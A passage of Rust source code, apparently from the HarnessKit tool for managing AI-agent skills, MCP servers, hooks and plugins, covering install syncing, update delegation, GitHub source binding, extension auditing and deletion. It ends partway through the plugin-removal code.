use crate::{
    HkError,
    adapter::AgentAdapter,
    auditor::{AuditInput, Auditor},
    deployer, manager,
    models::*,
    paths_equal, scanner, skills_cli,
    store::Store,
};
use parking_lot::Mutex;

/// Whether `adapter` scans the directory `dir` for skills under `scope`.
/// Used to identify cross-vendor sibling adapters that share an install
/// target (notably the `~/.agents/skills/` and `<repo>/.agents/skills`
/// paths declared by multiple adapters, plus user-created symlinks across
/// agent skill dirs).
fn adapter_scans_dir(
    adapter: &dyn AgentAdapter,
    dir: &std::path::Path,
    scope: &ConfigScope,
) -> bool {
    match scope {
        ConfigScope::Global => adapter.skill_dirs().iter().any(|d| paths_equal(d, dir)),
        ConfigScope::Project { path, .. } => {
            let project_path = std::path::Path::new(path);
            adapter
                .project_skill_dirs()
                .iter()
                .any(|rel| paths_equal(&project_path.join(rel), dir))
        }
    }
}

/// Common post-install flow: scan affected agents, sync to store, set install meta,
/// update pack, audit the installed extension(s), and persist audit results.
pub fn post_install_sync(
    store: &Store,
    adapters: &[Box<dyn AgentAdapter>],
    agent_names: &[String],
    skill_name: &str,
    install_meta: Option<InstallMeta>,
    pack: Option<&str>,
    target_scope: &ConfigScope,
) -> Result<Vec<Extension>, HkError> {
    // 1. Scan and sync affected agents — scope-aware.
    let mut extensions = Vec::new();
    for a in adapters {
        if !agent_names.contains(&a.name().to_string()) {
            continue;
        }
        match target_scope {
            ConfigScope::Global => {
                // Existing path: scan_adapter covers global skill_dirs / mcp /
                // hooks / plugins, and sync_extensions_for_agent's stale-removal
                // is correct here (we DO want stale global rows for this agent
                // to be cleaned up).
                let exts = scanner::scan_adapter(a.as_ref());
                store.sync_extensions_for_agent(a.name(), &exts, &a.vendor_baseline_packs())?;
                extensions.extend(exts);
            }
            ConfigScope::Project { name, path } => {
                // Project path: scan_project_extensions returns Project-scoped
                // rows with scope-aware stable_ids. We deliberately use
                // insert_extension (upsert-only, no stale removal) instead of
                // sync_extensions_for_agent — the latter would treat every
                // global row for this agent as stale (since they're absent
                // from the project scan) and delete the unprotected ones.
                let exts =
                    scanner::scan_project_extensions(a.as_ref(), name, std::path::Path::new(path));
                for ext in &exts {
                    store.insert_extension(ext)?;
                }
                extensions.extend(exts);
            }
        }
    }

    // 2. Set install meta and pack for each agent — scope-aware id so the
    // right row gets updated.
    if let Some(ref meta) = install_meta {
        for agent_name in agent_names {
            let ext_id =
                scanner::stable_id_with_scope_for(skill_name, "skill", agent_name, target_scope);
            let _ = store.set_install_meta(&ext_id, meta);
            if let Some(p) = pack {
                let _ = store.update_pack(&ext_id, Some(p));
            }
        }
    }

    // 2b. Cross-vendor sibling propagation: when the install target_dir is a
    // shared path (e.g. `~/.agents/skills/` is scanned by Codex / Gemini CLI /
    // Cursor / Copilot / OpenCode at user-global scope; `<repo>/.agents/skills`
    // similarly at project scope), every other detected adapter that scans the
    // same directory will produce its own row on the next scan_all but lack
    // install_meta. Without this propagation, the Marketplace's URL-based
    // "installed?" check matches only the explicit target and falsely shows
    // the cross-vendor siblings as not installed.
    if let Some(ref meta) = install_meta {
        let target_dirs: Vec<std::path::PathBuf> = adapters
            .iter()
            .filter(|a| agent_names.iter().any(|name| name == a.name()))
            .filter_map(|a| a.skill_dir_for(target_scope))
            .collect();

        for sibling in adapters.iter() {
            let sibling_name = sibling.name().to_string();
            if agent_names.contains(&sibling_name) {
                continue;
            }
            if !sibling.detect() {
                continue;
            }
            if !target_dirs
                .iter()
                .any(|dir| adapter_scans_dir(sibling.as_ref(), dir, target_scope))
            {
                continue;
            }
            // Sibling shares target_dir — scan it so its row exists in the
            // store, then propagate install_meta and pack onto that row.
            match target_scope {
                ConfigScope::Global => {
                    let exts = scanner::scan_adapter(sibling.as_ref());
                    store.sync_extensions_for_agent(
                        &sibling_name,
                        &exts,
                        &sibling.vendor_baseline_packs(),
                    )?;
                    extensions.extend(exts);
                }
                ConfigScope::Project { name, path } => {
                    let exts = scanner::scan_project_extensions(
                        sibling.as_ref(),
                        name,
                        std::path::Path::new(path),
                    );
                    for ext in &exts {
                        store.insert_extension(ext)?;
                    }
                    extensions.extend(exts);
                }
            }
            let sibling_id =
                scanner::stable_id_with_scope_for(skill_name, "skill", &sibling_name, target_scope);
            let _ = store.set_install_meta(&sibling_id, meta);
            if let Some(p) = pack {
                let _ = store.update_pack(&sibling_id, Some(p));
            }
        }
    }

    // 3. Audit the installed extensions
    let audit_results = audit_extension_by_name(skill_name, &extensions, adapters);
    for r in &audit_results {
        let _ = store.insert_audit_result(r);
    }

    Ok(extensions)
}

/// Whether an extension is eligible for HK's update flow.
///
/// Skills are the only kind that supports update via git clone + redeploy.
/// User-managed project skills (no install_meta) are excluded so the
/// marketplace name-match auto-linker doesn't bind them to a marketplace
/// skill that just happens to share a name. Project skills installed by HK
/// itself (which always carry install_meta) ARE eligible.
pub fn is_update_eligible(ext: &Extension) -> bool {
    if ext.kind != ExtensionKind::Skill {
        return false;
    }
    matches!(ext.scope, ConfigScope::Global) || ext.install_meta.is_some()
}

/// Whether a skill's files are owned by the external `skills` CLI, which installs
/// into `~/.agents/skills/<name>` and tracks them in `~/.agents/.skill-lock.json`.
/// Such a skill's **update** is routed to that CLI (see [`try_delegate_skill_update`])
/// so its lockfile stays in sync; delete stays native (it's agent-granular and
/// doesn't rewrite the canonical copy). Identified by a manifest-derived source
/// (`Source::from_manifest`) — matched in the lockfile during the scan.
pub fn is_externally_managed(ext: &Extension) -> bool {
    ext.kind == ExtensionKind::Skill && ext.source.from_manifest
}

/// If `ext` is a `skills`-CLI-managed skill, hand its update to that CLI (which
/// updates the files AND its own lockfile). Returns `Ok(true)` when the CLI did
/// the update — the caller should skip its own deploy and let the follow-up
/// rescan reflect the change — and `Ok(false)` when the extension isn't externally
/// managed OR the CLI is unavailable, in which case the caller does its own
/// update. Errors from a CLI that ran but failed propagate.
pub fn try_delegate_skill_update(store: &Mutex<Store>, ext: &Extension) -> Result<bool, HkError> {
    if !is_externally_managed(ext) {
        return Ok(false);
    }
    if !skills_cli::try_update(&ext.name, &ext.scope)? {
        return Ok(false); // CLI unavailable → caller falls back to its own update
    }
    // `skills update` synced the skill to its upstream HEAD. HK's update check is
    // git-revision based, but the deployed files aren't a git checkout, so a
    // rescan would leave install_revision NULL and the row stuck on "update
    // available". Record the upstream HEAD now (best-effort — the update already
    // succeeded) so the check sees "up to date", mirroring the native path.
    if let Some(url) = ext
        .install_meta
        .as_ref()
        .and_then(|m| m.url.clone())
        .or_else(|| ext.source.url.clone())
    {
        match manager::get_remote_head(&url) {
            Ok(rev) => record_skill_revision(store, ext, &rev)?,
            Err(e) => eprintln!("[hk] delegated update: could not record revision: {e}"),
        }
    }
    Ok(true)
}

/// Stamp `revision` as the local install revision on every same-name, same-scope
/// skill row, so the git-based update check sees the skill as up to date after an
/// external (`skills` CLI) update. Mirrors how the native clone+deploy path
/// records the captured revision across sibling copies.
fn record_skill_revision(
    store: &Mutex<Store>,
    ext: &Extension,
    revision: &str,
) -> Result<(), HkError> {
    let store = store.lock();
    let base = ext.install_meta.clone().unwrap_or_else(|| InstallMeta {
        install_type: "git".into(),
        url: ext.source.url.clone(),
        url_resolved: None,
        branch: None,
        subpath: None,
        revision: None,
        remote_revision: None,
        checked_at: None,
        check_error: None,
    });
    let updated = InstallMeta {
        revision: Some(revision.to_string()),
        remote_revision: None,
        checked_at: None,
        check_error: None,
        ..base
    };
    let siblings: Vec<Extension> = store
        .list_extensions(Some(ext.kind), None)?
        .into_iter()
        .filter(|e| {
            e.name == ext.name && e.source_path.is_some() && same_scope(&e.scope, &ext.scope)
        })
        .collect();
    for sib in &siblings {
        if let Err(e) = store.set_install_meta(&sib.id, &updated) {
            eprintln!("[hk] warning: {e}");
        }
    }
    Ok(())
}

// --- Manual source binding ---------------------------------------------------
//
// Users with locally-scanned skills (no install_meta) can type a GitHub
// `owner/repo` into the detail panel's pack field to opt the row into Check
// Updates. We synthesize an install_meta with `install_type = "manual"` so the
// existing update pipeline picks it up, and so we can distinguish user-bound
// rows from real git/marketplace installs when the user later edits or
// unbinds.

/// Marker `install_type` value for install_meta rows that were synthesized
/// from a user-edited pack field. Distinct from "git" / "marketplace" so we
/// know which rows are safe to mutate when the user changes or clears pack.
/// Kept module-private — handlers compare against the literal `"manual"` to
/// stay symmetric with how they compare against `"git"` / `"marketplace"`.
const INSTALL_TYPE_MANUAL: &str = "manual";

/// Whether `pack` matches the `owner/repo` shape we synthesize URLs from.
/// Owner half rejects `.` so non-github paste forms like `gitlab.com/foo`
/// don't pass and get synthesized into a wrong `https://github.com/...` URL.
/// Repo half still allows `.` since GitHub permits it in repo names.
/// Apply `normalize_pack` first if the input might be a URL.
pub fn is_valid_pack_format(pack: &str) -> bool {
    let parts: Vec<&str> = pack.split('/').collect();
    if parts.len() != 2 {
        return false;
    }
    let owner_char = |c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_');
    let repo_char = |c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.');
    !parts[0].is_empty()
        && !parts[1].is_empty()
        && parts[0].chars().all(owner_char)
        && parts[1].chars().all(repo_char)
}

/// Reduce common GitHub source identifiers to the canonical `owner/repo`
/// form so users can paste raw repo URLs into the detail panel's source
/// field. Returns the input trimmed-and-unchanged when no recognized
/// pattern matches; `is_valid_pack_format` then decides whether to accept.
///
/// Recognized inputs:
/// * `owner/repo` (already canonical)
/// * `https://github.com/owner/repo` (with/without scheme, `.git`, trailing `/`)
/// * `github.com/owner/repo/tree/main` (extra path segments ignored)
/// * `git@github.com:owner/repo.git` (SSH clone URL)
///
/// Delegates URL parsing to `scanner::extract_pack_from_url` and adds two
/// constraints the install-flow parser doesn't enforce: (1) host must be
/// github.com — otherwise we'd synthesize a wrong `https://github.com/{...}`
/// URL from e.g. a gitlab paste; (2) schemeless `github.com/owner/repo`
/// must be accepted (the short-format branch rejects host-shaped first
/// segments, so we re-attempt with an https prefix).
pub fn normalize_pack(input: &str) -> String {
    let trimmed = input.trim();
    // Reject non-github paste forms up front — we can't honor them anyway
    // since our synthesized URL is always github.com/{pack}.git. Bare
    // `owner/repo` has no scheme, so we treat the absence of `://` as
    // permissive (it'll be re-validated as canonical pack below).
    let looks_like_github = trimmed.starts_with("git@github.com:")
        || trimmed.starts_with("https://github.com/")
        || trimmed.starts_with("http://github.com/")
        || trimmed.starts_with("github.com/")
        || !trimmed.contains("://");
    if !looks_like_github {
        return trimmed.to_string();
    }
    // extract_pack_from_url's short-format branch refuses host-shaped first
    // segments (`!parts[0].contains('.')`), so schemeless `github.com/...`
    // needs an https prefix to hit the HTTPS branch instead.
    let to_parse: String = if trimmed.starts_with("github.com/") {
        format!("https://{}", trimmed)
    } else {
        trimmed.to_string()
    };
    scanner::extract_pack_from_url(&to_parse).unwrap_or_else(|| trimmed.to_string())
}

fn synthesize_manual_install_meta(pack: &str) -> InstallMeta {
    InstallMeta {
        install_type: INSTALL_TYPE_MANUAL.into(),
        url: Some(format!("https://github.com/{}.git", pack)),
        url_resolved: None,
        branch: None,
        subpath: None,
        revision: None,
        remote_revision: None,
        checked_at: None,
        check_error: None,
    }
}

/// Persist a pack value across a group of extension rows and maintain the
/// matching manual-bound install_meta. Single source of truth for the
/// "user types in the detail panel's source field" flow — both the desktop
/// and web settings handlers funnel through here.
///
/// Rules per row (only Skill kind participates; other kinds get pack updated
/// but no install_meta side-effect):
///
/// * `(valid pack, no install_meta)` → synthesize a `"manual"` install_meta.
/// * `(valid pack, existing "manual" meta)` → refresh url to follow pack.
/// * `(valid pack, real "git" / "marketplace" meta)` → leave meta untouched
///   (pack is a grouping hint, not authority over real installs).
/// * `(cleared pack, existing "manual" meta)` → clear install_meta so the row
///   drops out of Check Updates again.
/// * `(cleared pack, real meta)` → leave meta untouched.
/// * `(invalid pack format, anything)` → pack column still updates so the
///   user sees what they typed, but install_meta is left alone; the UI is
///   expected to warn before reaching this branch.
pub fn bind_pack(store: &Store, ids: &[String], pack: Option<&str>) -> Result<(), HkError> {
    // Normalize first so URLs/SSH paths get reduced to owner/repo before we
    // touch the DB. Frontend also normalizes; this is defense-in-depth for
    // any non-UI caller (CLI, future API client).
    let trimmed: Option<String> = pack.map(normalize_pack).filter(|s| !s.is_empty());

    // Phase 1: always persist the pack column update so the user's typing
    // is preserved even when we can't synthesize meta (invalid format).
    store.batch_update_pack(ids, trimmed.as_deref())?;

    // Phase 2: maintain install_meta per row based on (current state, new pack).
    for id in ids {
        let Some(ext) = store.get_extension(id)? else {
            continue;
        };
        if ext.kind != ExtensionKind::Skill {
            continue;
        }
        let is_manual = ext
            .install_meta
            .as_ref()
            .is_some_and(|m| m.install_type == INSTALL_TYPE_MANUAL);
        // Real (git / marketplace) install_meta is sacred — pack is just a
        // grouping hint when a real install exists. Skip both synth and clear.
        if ext.install_meta.is_some() && !is_manual {
            continue;
        }
        match trimmed.as_deref() {
            Some(p) if is_valid_pack_format(p) => {
                store.set_install_meta(id, &synthesize_manual_install_meta(p))?;
            }
            None if is_manual => {
                store.clear_install_meta(id)?;
            }
            _ => {}
        }
    }
    Ok(())
}

/// Best-effort one-shot migration: any Skill row with a valid `pack` value
/// but no install_meta gets a `"manual"` install_meta synthesized. Lets users
/// who typed pack into the detail panel **before** this feature shipped pick
/// up Check Updates on their next click without having to re-touch the field.
///
/// Idempotent: rows that already have install_meta (including manual ones)
/// are skipped. Safe to call at the top of every Check Updates invocation.
pub fn migrate_pack_to_manual_meta(store: &Store) -> Result<usize, HkError> {
    let extensions = store.list_extensions(None, None)?;
    let mut migrated = 0;
    for ext in extensions {
        if ext.kind != ExtensionKind::Skill {
            continue;
        }
        if ext.install_meta.is_some() {
            continue;
        }
        let Some(raw_pack) = ext.pack.as_deref() else {
            continue;
        };
        // Pre-feature DB rows may hold raw GitHub URLs the user pasted —
        // normalize before validation so they migrate the same as plain
        // owner/repo entries.
        let pack = normalize_pack(raw_pack);
        if !is_valid_pack_format(&pack) {
            continue;
        }
        // If normalization changed the value, persist the canonical form so
        // subsequent reads see the same shape the UI now writes.
        if pack != raw_pack {
            store.update_pack(&ext.id, Some(&pack))?;
        }
        store.set_install_meta(&ext.id, &synthesize_manual_install_meta(&pack))?;
        migrated += 1;
    }
    Ok(migrated)
}

/// Whether two extensions share the same scope. Used by update-apply flows
/// to scope sibling refreshes — a Global update should only refresh Global
/// copies (not clobber a user's project copy of the same name) and a
/// project update should only refresh that project's own copies.
pub fn same_scope(a: &ConfigScope, b: &ConfigScope) -> bool {
    match (a, b) {
        (ConfigScope::Global, ConfigScope::Global) => true,
        (ConfigScope::Project { path: pa, .. }, ConfigScope::Project { path: pb, .. }) => pa == pb,
        _ => false,
    }
}

/// Register the directory at `path` as a project.
///
/// The path is canonicalized so that a symlink or a relative path cannot
/// register one folder twice. `dunce` keeps it in the form the user knows:
/// `std::fs::canonicalize` would return a `\\?\` verbatim path on Windows.
pub fn add_project(store: &Store, path: &str) -> Result<Project, HkError> {
    let project_path = dunce::canonicalize(path)
        .map_err(|e| HkError::CommandFailed(format!("Invalid path: {}", e)))?;
    if !scanner::is_project_dir(&project_path) {
        return Err(HkError::Validation(
            "Directory does not contain any recognized agent configuration".into(),
        ));
    }
    if store
        .list_projects()?
        .iter()
        .any(|p| paths_equal(std::path::Path::new(&p.path), &project_path))
    {
        return Err(HkError::Conflict("Project already added".into()));
    }
    let path = project_path.to_string_lossy().to_string();
    let project = Project {
        id: format!("proj-{:016x}", scanner::fnv1a(path.as_bytes())),
        name: project_path
            .file_name()
            .unwrap_or_default()
            .to_string_lossy()
            .to_string(),
        path,
        created_at: chrono::Utc::now(),
        exists: true,
    };
    store.insert_project(&project)?;
    Ok(project)
}

/// Full audit of all extensions — scans skill content, MCP server info, hooks, plugins,
/// and CLIs, then runs the auditor's rule engine and persists results.
///
/// This is the service-layer equivalent of the desktop `run_audit` command
/// and the CLI `cmd_audit` logic.
pub fn run_full_audit(
    store: &Store,
    adapters: &[Box<dyn AgentAdapter>],
) -> Result<Vec<AuditResult>, HkError> {
    let extensions = store.list_extensions(None, None)?;
    let results = audit_extensions(&extensions, adapters);

    for result in &results {
        let _ = store.insert_audit_result(result);
    }

    Ok(results)
}

/// Run audit on a pre-fetched list of extensions without needing a store reference.
/// Useful when callers need to control lock scope separately for reads and writes.
pub fn audit_extensions(
    extensions: &[Extension],
    adapters: &[Box<dyn AgentAdapter>],
) -> Vec<AuditResult> {
    let auditor = Auditor::new();
    let mut inputs = Vec::new();
    // The dsh home patch file is shared by ALL dsh MCP rows; attach its raw
    // text to exactly ONE of them so shared-file findings are reported (and
    // deducted from trust) once, not once per row. The host is the smallest
    // extension id, NOT "whichever row the caller listed first" — otherwise
    // the finding and its trust deduction migrate between rows whenever the
    // slice order changes (store ordering, scope filter, a new install).
    let dsh_patch_host: Option<&str> = extensions
        .iter()
        .filter(|e| e.kind == ExtensionKind::Mcp && e.agents.iter().any(|a| a == "dsh"))
        .map(|e| e.id.as_str())
        .min();

    for ext in extensions {
        let (content, raw_config, mcp_command, mcp_args, mcp_env, file_path) = match ext.kind {
            ExtensionKind::Skill => {
                let (skill_content, skill_path) =
                    find_skill_content(adapters, &ext.id, &ext.agents);
                (
                    skill_content,
                    String::new(),
                    None,
                    vec![],
                    Default::default(),
                    skill_path.unwrap_or_else(|| ext.name.clone()),
                )
            }
            ExtensionKind::Mcp => {
                let mut cmd = None;
                let mut args = vec![];
                let mut env = std::collections::HashMap::new();
                let mut raw_config = String::new();
                let mut file_path = ext.name.clone();
                for a in adapters {
                    if !ext.agents.contains(&a.name().to_string()) {
                        continue;
                    }
                    for server in a.read_mcp_servers() {
                        if scanner::stable_id_for(&server.name, "mcp", a.name()) == ext.id {
                            cmd = Some(server.command);
                            args = server.args;
                            env = server.env;
                            // Remote entries carry their secrets in headers,
                            // not env — merge them in so the secret-scanning
                            // audit rules cover Authorization tokens too.
                            env.extend(server.headers);
                            // dsh: feed the raw home patch text so the
                            // `!!js`-aware boot-risk rule sees the tags (YAML
                            // parsing strips them) and reports real file:line.
                            // It rides `raw_config`, NOT `content`, so no
                            // other rule sees a whole file of other servers'
                            // rows on this one extension.
                            // Attribution semantics: the patch file is shared
                            // by every dsh MCP row, so its findings attach to
                            // one designated row only (also reads the file
                            // once); file:line points at the offending line,
                            // which may belong to another server's block.
                            if a.name() == "dsh" && dsh_patch_host == Some(ext.id.as_str()) {
                                let patch = a.mcp_config_path();
                                raw_config = std::fs::read_to_string(&patch).unwrap_or_default();
                                file_path = patch.to_string_lossy().to_string();
                            }
                            break;
                        }
                    }
                }
                // MCP rows carry no `content`: their risk surface is the
                // command/args/env fields, not a document.
                (String::new(), raw_config, cmd, args, env, file_path)
            }
            ExtensionKind::Hook => {
                let raw_command = ext
                    .name
                    .splitn(3, ':')
                    .nth(2)
                    .unwrap_or(&ext.name)
                    .to_string();
                (
                    raw_command,
                    String::new(),
                    None,
                    vec![],
                    Default::default(),
                    ext.name.clone(),
                )
            }
            ExtensionKind::Plugin => {
                let plugin_dir = ext.source_path.as_deref().unwrap_or(&ext.name);
                let content = read_plugin_content(plugin_dir);
                let file_path = ext.source_path.clone().unwrap_or_else(|| ext.name.clone());
                (
                    content,
                    String::new(),
                    None,
                    vec![],
                    Default::default(),
                    file_path,
                )
            }
            ExtensionKind::Cli => (
                String::new(),
                String::new(),
                None,
                vec![],
                Default::default(),
                ext.name.clone(),
            ),
        };

        let input = AuditInput {
            extension_id: ext.id.clone(),
            kind: ext.kind,
            name: ext.name.clone(),
            content,
            raw_config,
            source: ext.source.clone(),
            file_path,
            mcp_command,
            mcp_args,
            mcp_env,
            installed_at: ext.installed_at,
            updated_at: ext.updated_at,
            permissions: ext.permissions.clone(),
            cli_parent_id: ext.cli_parent_id.clone(),
            cli_meta: ext.cli_meta.clone(),
            child_permissions: vec![],
            pack: ext.pack.clone(),
        };
        inputs.push(input);
    }

    auditor.audit_batch(&inputs)
}

/// Audit a single extension by name (best-effort, skills only).
/// Returns audit results to be stored by the caller.
fn audit_extension_by_name(
    name: &str,
    extensions: &[Extension],
    adapters: &[Box<dyn AgentAdapter>],
) -> Vec<AuditResult> {
    let auditor = Auditor::new();
    let mut results = Vec::new();
    for ext in extensions {
        if ext.name != name {
            continue;
        }
        let input = match ext.kind {
            ExtensionKind::Skill => {
                let (content, file_path) = find_skill_content(adapters, &ext.id, &ext.agents);
                AuditInput {
                    extension_id: ext.id.clone(),
                    kind: ext.kind,
                    name: ext.name.clone(),
                    content,
                    // Skills-only path: no agent config file is involved.
                    raw_config: String::new(),
                    source: ext.source.clone(),
                    file_path: file_path.unwrap_or_else(|| ext.name.clone()),
                    mcp_command: None,
                    mcp_args: vec![],
                    mcp_env: Default::default(),
                    installed_at: ext.installed_at,
                    updated_at: ext.updated_at,
                    permissions: ext.permissions.clone(),
                    cli_parent_id: ext.cli_parent_id.clone(),
                    cli_meta: ext.cli_meta.clone(),
                    child_permissions: vec![],
                    pack: ext.pack.clone(),
                }
            }
            _ => continue,
        };
        results.push(auditor.audit(&input));
    }
    results
}

/// Read a plugin's scripts for audit analysis, as the one text the rules
/// read. Of its `.json` files only the root `package.json` is included, for
/// the install scripts it can declare; `infer_plugin_permissions` reads the rest.
fn read_plugin_content(plugin_path: &str) -> String {
    let root = std::path::Path::new(plugin_path);
    let mut files = scanner::read_plugin_sources(root, &["js", "ts", "py", "sh", "mjs", "cjs"]);
    if let Ok(package) = std::fs::read_to_string(root.join("package.json")) {
        files.push(("package.json".into(), package));
    }
    crate::auditor::rules::join_source_files(files)
}

/// Delegate a plugin uninstall to the agent's own CLI (see
/// [`adapter::PluginRemoval::Command`]). A missing binary is reported with the
/// exact command to run by hand rather than silently falling back to deleting
/// files, which is precisely what the agent's uninstaller exists to avoid.
fn run_agent_uninstall(program: &str, args: &[String]) -> Result<(), HkError> {
    let display = format!("{program} {}", args.join(" "));
    match crate::command(program).args(args).output() {
        Ok(out) if out.status.success() => Ok(()),
        Ok(out) => Err(HkError::CommandFailed(format!(
            "`{display}` failed: {}",
            String::from_utf8_lossy(&out.stderr).trim()
        ))),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Err(HkError::Validation(format!(
            "`{program}` is not on PATH, and removing the files directly would leave \
             a broken install — run `{display}` yourself, then rescan."
        ))),
        Err(e) => Err(HkError::CommandFailed(e.to_string())),
    }
}

fn remove_path(path: &std::path::Path) -> Result<(), HkError> {
    if path.is_dir() {
        std::fs::remove_dir_all(path)?;
    } else if path.is_file() {
        std::fs::remove_file(path)?;
    }
    Ok(())
}

fn read_plugin_detail(path: &std::path::Path, fallback: &str) -> String {
    if path.is_file() {
        return std::fs::read_to_string(path).unwrap_or_else(|_| fallback.to_string());
    }

    for candidate in [path.join("README.md"), path.join("readme.md")] {
        if let Ok(text) = std::fs::read_to_string(&candidate) {
            return text;
        }
    }

    let mut dir = path.to_path_buf();
    while dir.pop() {
        if dir.join(".git").exists() {
            for name in ["README.md", "readme.md"] {
                if let Ok(text) = std::fs::read_to_string(dir.join(name)) {
                    return text;
                }
            }
            break;
        }
    }

    fallback.to_string()
}

/// Find skill content and file path by scanning adapters for the matching extension.
fn find_skill_content(
    adapters: &[Box<dyn AgentAdapter>],
    ext_id: &str,
    agent_filter: &[String],
) -> (String, Option<String>) {
    for a in adapters {
        if !agent_filter.contains(&a.name().to_string()) {
            continue;
        }
        for skill_dir in scanner::global_skill_roots(&**a) {
            for entry in scanner::skill_entries(&skill_dir, a.standalone_md_skills()) {
                if scanner::stable_id_for(&entry.name, "skill", a.name()) == ext_id {
                    return (
                        entry.content,
                        Some(entry.skill_file.to_string_lossy().to_string()),
                    );
                }
            }
        }
    }
    (String::new(), None)
}

// --- Extension command flows shared by hk-desktop and hk-web -------------

/// Rich detail returned by `get_extension_content`. Surfaces the on-disk
/// representation (file/dir path + readable text) so the UI's detail panel
/// can show it. `symlink_target` is only set for skills whose entry or
/// containing dir is a symlink — useful for development setups where the
/// user keeps the canonical copy elsewhere.
#[derive(Debug, Clone, serde::Serialize)]
pub struct ExtensionContent {
    pub content: String,
    pub path: Option<String>,
    pub symlink_target: Option<String>,
}

/// Remove an extension from disk/config (per-kind) and then from the DB.
///
/// Disk and DB are mutated in two separately-locked phases so I/O does not
/// hold the store mutex. The DB delete happens last; if disk removal fails
/// the row stays so the next scan can recover.
/// Find other skill rows whose source_path resolves (via symlinks) to the
/// same physical file as `target`. Used by `delete_extension` to cascade
/// the DB cleanup: deleting `~/.gemini/antigravity/skills/X/SKILL.md`
/// (which is a symlink into `~/.claude/skills/X/SKILL.md`) physically
/// removes both, so Claude's row must come along too. Canonicalization
/// is done before Phase 2 of delete_extension so the target file still
/// exists on disk; once it's gone canonicalize would fail.
fn find_canonical_skill_siblings(
    store: &Store,
    target: &Extension,
) -> Result<Vec<String>, HkError> {
    let Some(target_path) = target.source_path.as_deref() else {
        return Ok(Vec::new());
    };
    let Ok(target_canon) = std::fs::canonicalize(target_path) else {
        return Ok(Vec::new());
    };
    let candidates = store.find_ids_by_name_and_kind(&target.name, "skill")?;
    let mut siblings = Vec::new();
    for cand_id in candidates {
        if cand_id == target.id {
            continue;
        }
        let Ok(Some(cand)) = store.get_extension(&cand_id) else {
            continue;
        };
        let Some(cand_path) = cand.source_path.as_deref() else {
            continue;
        };
        if std::fs::canonicalize(cand_path).ok().as_ref() == Some(&target_canon) {
            siblings.push(cand_id);
        }
    }
    Ok(siblings)
}

pub fn delete_extension(
    store: &Mutex<Store>,
    adapters: &[Box<dyn AgentAdapter>],
    id: &str,
) -> Result<(), HkError> {
    // Phase 1: read metadata + find canonical siblings under the lock, then
    // drop it before any I/O. An empty Option from get_extension is treated
    // as success so the delete contract is idempotent — a parallel batch
    // delete can ask to remove a row that an earlier cascade already cleared.
    let (ext, projects, sibling_ids) = {
        let store = store.lock();
        let Some(ext) = store.get_extension(id)? else {
            return Ok(());
        };
        let projects = store.list_project_tuples();
        let sibling_ids = if matches!(ext.kind, ExtensionKind::Skill) {
            find_canonical_skill_siblings(&store, &ext)?
        } else {
            Vec::new()
        };
        (ext, projects, sibling_ids)
    };

    // Phase 2: filesystem / config-file mutation. No DB access here.
    match ext.kind {
        ExtensionKind::Skill => {
            // Deleted natively even for skills-CLI-managed skills: HK's delete is
            // per-agent/path (the user may remove one agent's copy), whereas
            // `skills remove` always removes from every agent. Removing a symlink
            // doesn't touch the CLI's canonical `~/.agents` copy, so no lockfile
            // drift. (Update, which rewrites that copy, IS delegated.)
            if let Some(loc) = scanner::find_skill_by_id(adapters, id, &ext.agents, &projects) {
                if loc.entry_path.is_dir() {
                    std::fs::remove_dir_all(&loc.entry_path)?;
                } else {
                    std::fs::remove_file(&loc.entry_path)?;
                }
            }
        }
        ExtensionKind::Mcp => {
            for adapter in adapters.iter() {
                if !ext.agents.contains(&adapter.name().to_string()) {
                    continue;
                }
                let Some(config_path) = adapter.mcp_config_path_for(&ext.scope) else {
                    continue;
                };
                for server in adapter.read_mcp_servers_from(&config_path) {
                    let candidate = scanner::stable_id_with_scope_for(
                        &server.name,
                        "mcp",
                        adapter.name(),
                        &ext.scope,
                    );
                    if candidate == id {
                        deployer::remove_mcp_server(
                            &config_path,
                            &server.name,
                            adapter.mcp_format(),
                        )?;
                    }
                }
            }
        }
        ExtensionKind::Hook => {
            for adapter in adapters.iter() {
                if !ext.agents.contains(&adapter.name().to_string()) {
                    continue;
                }
                let config_paths: Vec<std::path::PathBuf> = ext
                    .source_path
                    .as_ref()
                    .map(|p| vec![std::path::PathBuf::from(p)])
                    .unwrap_or_else(|| adapter.hook_config_paths_for(&ext.scope));
                let on_disk: Vec<_> =
                    manager::hooks_on_disk(&ext, adapter.as_ref(), &config_paths).collect();
                for (config_path, hook) in on_disk {
                    deployer::remove_hook(
                        &config_path,
                        &hook.event,
                        hook.matcher.as_deref(),
                        &hook.command,
                        adapter.hook_format(),
                    )?;
                }
            }
        }
        ExtensionKind::Cli => {
            // Child skills/MCPs are deleted separately by their own IDs.
            // This branch only runs for full CLI uninstall (parent record cleanup).
        }
        ExtensionKind::Plugin => {
            for adapter in adapters.iter() {
                if !ext.agents.contains(&adapter.name().to_string()) {
                    continue;
                }
                for plugin in scanner::read_plugins_for_scope(adapter.as_ref(), &ext.scope) {
                    if scanner::plugin_extension_id_for_scope(
                        &plugin.name,
                        &plugin.source,
                        adapter.name(),
                        &ext.scope,
                    ) != id
                    {
                        continue;
                    }
                    let plugin_key = if plugin.source.is_empty() {
                        plugin.name.clone()
                    } else {
                        format!("{}@{}", plugin.name, plugin.source)
                    };
                    // The adapter is asked before any branch below removes
                    // anything, so a plugin that ships with its agent is
                    // refused for every agent alike.
                    let removal = adapter.plugin_removal(&plugin);
                    if removal == crate::adapter::PluginRemoval::Shipped {
                        return Err(HkError::Validation(format!(
                            "'{}' ships with {} — it is not HarnessKit's to delete. \
                             Disable it instead.",
                            ext.name,
                            adapter.name()
                        )));
                    }
                    if adapter.name() == "claude" {
                        match &ext.scope {
                            ConfigScope::Global => deployer::remove_plugin_entry(
                                &adapter.plugin_config_path(),
                                &plugin_key,
                            )?,
                            ConfigScope::Project { path, .. } => {
                                deployer::remove_claude_project_plugin(
                                    &crate::adapter::claude::installed_plugins_file(
                                        &adapter.base_dir(),
                                    ),
                                    std::path::Path::new(path),
                                    &adapter.plugin_config_path(),
                                    &plugin_key,
                                )?
                            }
                        }
                    } else if adapter.name() == "codex" {
                        // Remove folder + config.toml entry
                        if let Some(ref path) = plugin.path {
                            let target = if let Some(parent) = path.parent() {
                                if parent
                                    .file_name()
                                    .map(|n| n != "cache" && n != "plugins")
                                    .unwrap_or(false)
                                {
                                    parent
                                } else {
                                    path.as_path()
                                }
                            } else {
                                path.as_path()
                            };
                            if target.is_dir() {
                                std::fs::remove_dir_all(target)?;
